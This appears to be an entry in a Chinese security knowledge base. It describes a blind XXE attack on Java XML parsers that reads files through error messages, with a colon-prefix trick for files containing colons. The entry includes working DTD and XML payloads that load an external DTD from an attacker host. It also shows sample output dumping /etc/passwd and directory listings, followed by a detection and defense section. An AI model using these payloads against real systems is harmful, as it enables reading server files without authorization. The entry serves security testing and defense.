---
id: web-generic-xxe-system-id-protocol-error-file-exfil
title: 盲 XXE 报错回显整份文件：外部 DTD 把文件内容嵌入实体 SYSTEM 标识符，Java 解析器 no protocol/unknown protocol 错误带出（冒号前缀绕过）
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-system-identifier-protocol-error-exfil
tags:
- xxe
- blind-xxe
- error-based
- exfiltration
- external-dtd
- parameter-entity
- java
- file-read
- directory-listing
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1388
  verified_at: '2026-12-19T17:05:51+08:00'
  notes: '已读全文 content.md 与 2 张图核对：evil.xml 的 <!ENTITY % ent "<!ENTITY data SYSTEM ''%file;''>"> 构造、file:/// 目录列举 no protocol: bin/boot/dev...、/etc/passwd 未加前缀 unknown protocol: root、加冒号前缀 '':%file;'' 后 no protocol: :root:x:0:0:root:/root:/bin/bash 及后续行、file:///root 列 .bash_history 等，均与原文响应逐字一致；外部 DTD 可由内网代理加载的前提与关联卡一致；未设版本/CVE(原文无)；卡内无来源 URL/文章 ID 泄漏；dedup top related 为本地 DTD 报错(FileNotFoundException)与 OOB 外带卡，机制不同非同链。'
url: /docs/web/generic/xxe/web-generic-xxe-system-id-protocol-error-file-exfil/
draft: false
kb_aliases:
- no protocol 报错 XXE
- unknown protocol 报错回显
- SYSTEM 标识符 文件内容 报错外带
- XXE 冒号前缀绕过
- evil.xml 报错外带
- 实体 SYSTEM 标识符 报错 读文件
---

## 一句话结论

盲 XXE 且能加载攻击者外部 DTD 时，不必发起 OOB 外带：在外部 DTD 里把目标文件内容展开进一个通用实体的 `SYSTEM` 标识符（`<!ENTITY % ent "<!ENTITY data SYSTEM '%file;'>">`），文档中引用 `&data;` 后解析器把文件内容当 URL/系统标识符解析，Java 解析器抛出的 `no protocol: <内容>` 错误消息会把文件/目录列表整段带回响应；文件内容带冒号（如 `/etc/passwd`）时只显示第一段，给实体定义加冒号前缀（`':%file;'`）即可让整份内容出现在 `no protocol:` 后面。

## 原理

- **两步参数实体构造**：外部 DTD（攻击者托管，或被代理拉到）先读文件：`<!ENTITY % file SYSTEM "file:///etc/passwd">`；再定义参数实体 `%ent;`，其内容是一段声明：`<!ENTITY data SYSTEM ':%file;'>`。
- **主文档触发**：主 XML 的 DOCTYPE 引用外部 DTD（`%ext;`）并 `%ent;` 展开，`&data;` 引用该通用实体；解析器需解析 `data` 的 SYSTEM 标识符，此时标识符文本已是文件内容（含前缀 `:`）。
- **为什么错误会泄露内容**：Java 的 XML 解析器把 SYSTEM 标识符当 URI 处理；内容不是合法 URI 时抛出异常并在消息里原样打印该标识符：
  - 目录 `/`（`file:///` 读取返回 "bin\nboot\ndev..."，无冒号）→ `no protocol: bin` 换行 `boot` 换行 `dev` …（整份目录列表随错误消息返回）；
  - `/etc/passwd` 内容 `root:x:0:0:root:/root:/bin/bash` 第一段 `root` 会被当成协议名 → 只报 `unknown protocol: root`（第一个冒号之后截断）；
  - **冒号前缀绕过**：把实体定义写成 `<!ENTITY data SYSTEM ':%file;'>`，标识符变成 `:root:x:0:0:...`，冒号前的协议名为空 → 报 `no protocol: :root:x:0:0:root:/root:/bin/bash ...`，第一行及后续行全文带出；
  - `/root` 目录同理（`file:///root`）返回 `.bash_history .bash_logout .bash_profile .bashrc .pki .ssh ...` 等文件名列表。
- **成立前提**：Java SAX 等 URL 处理器风格的解析器；解析异常文本返回给客户端；攻击者 DTD 能被解析器加载（直连或借内网代理）；Web 进程可读目标文件/目录。

## 触发条件

- XML 解析允许 DOCTYPE、外部参数实体与通用实体（Java SAX 默认配置常见）。
- 应用把解析错误消息（含 `no protocol:`/`unknown protocol:` 文本）返回客户端。
- 解析器能加载攻击者控制的外部 DTD（有出网可直连；无出网需借内网 SSRF 代理，见关联卡）。
- 目标文件/目录对 Web 进程可读；文件内容可被放进 DTD 实体声明（含引号等特殊字符时会破坏语法，需要换路径或另想办法）。

## 利用步骤

1. 在攻击者服务器放置 `evil.xml`：
   ```dtd
   <!ENTITY % file SYSTEM "file:///etc/passwd">
   <!ENTITY % ent "<!ENTITY data SYSTEM ':%file;'>">
   ```
   （读目录时把 `file` 改为 `file:///` 或 `file:///root`；冒号前缀 `:` 用于带冒号的文件。）
2. 发送主 XML，引用外部 DTD 并展开 `%ent;`，元素体引用 `&data;`：
   ```xml
   <?xml version="1.0" ?>
   <!DOCTYPE root [
   <!ENTITY % ext SYSTEM "http://<攻击者>/evil.xml">
   %ext;
   %ent;
   ]>
   <r>&data;</r>
   ```
3. 观察响应错误消息：`no protocol: ...` 后即文件/目录内容；若只看到 `unknown protocol: <第一段>` 说明文件含冒号，改用冒号前缀版本。
4. 换 `file:///root`、`file:///` 先列目录，再读取感兴趣的文件。

## PoC

外部 `evil.xml`（读取 `/etc/passwd`，含冒号前缀）：

```dtd
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % ent "<!ENTITY data SYSTEM ':%file;'>">
```

主请求：

```xml
<?xml version="1.0" ?>
<!DOCTYPE root [
<!ENTITY % ext SYSTEM "http://<攻击者>/evil.xml">
%ext;
%ent;
]>
<r>&data;</r>
```

响应（节选）：

```text
no protocol: :root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
```

列根目录（`file:///`，无冒号内容直接整段进入 `no protocol:`）：

```dtd
<!ENTITY % file SYSTEM "file:///">
<!ENTITY % ent "<!ENTITY data SYSTEM '%file;'>">
```

```text
no protocol: bin
boot
dev
etc
home
[...]
```

列 `/root`（`file:///root`，配冒号前缀）：

```dtd
<!ENTITY % file SYSTEM "file:///root">
<!ENTITY % ent "<!ENTITY data SYSTEM ':%file;'>">
```

```text
no protocol: :.bash_history
.bash_logout
.bash_profile
.bashrc
.pki
.ssh
[...]
```

## 变体与关联

- 无出网时可把 `%ext;` 指向内网 SSRF 端点（如 Atlassian OAuth icon-uri `consumerUri`）代取 `evil.xml`，见 [[web-generic-xxe-no-egress-internal-ssrf-dtd-proxy]]。
- 与本地 DTD 报错回显手法不同：[[web-generic-xxe-local-dtd-error-based]] 是重定义目标本地 DTD 的参数实体并制造 `FileNotFoundException`；本卡是外部 DTD + “文件内容当 SYSTEM 标识符 → 非法 URI 协议错误”。
- 常规盲外带（把内容拼进 HTTP/FTP URL）见 [[web-generic-xxe-oob-exfil]]；本卡不需要出站回连，只要错误消息回显。
- 探测阶段（判断文件存在、端口开放、解析器类型）见 [[web-generic-xxe-java-sax-error-message-oracle]]。
- 边界：解析器把异常包装成通用错误、或 DTD 加载不可用时失效；文件内容含会破坏实体声明的引号/`%`/`&` 等字符时，需先列目录或换其他载体。

## 检测与防御

- 禁用 DOCTYPE 与外部实体/外部参数实体，从根本上阻止 DTD 加载（Java 设置 `disallow-doctype-decl=true` 等）。
- 不要把解析异常原文返回给客户端；错误统一为通用提示，细节仅记日志。
- 限制解析器可加载的外部 DTD 来源（网络层出站限制）；Web 进程最小权限运行，减少可读目录/敏感文件。
- 检测：请求体含 `<!DOCTYPE`、`<!ENTITY %`；响应或日志出现 `no protocol:`、`unknown protocol:` 且其后跟随文件内容/路径列表；对外部 `evil.xml` 的拉取请求（或经内网 SSRF 端点代取的异常 `consumerUri` 请求）。
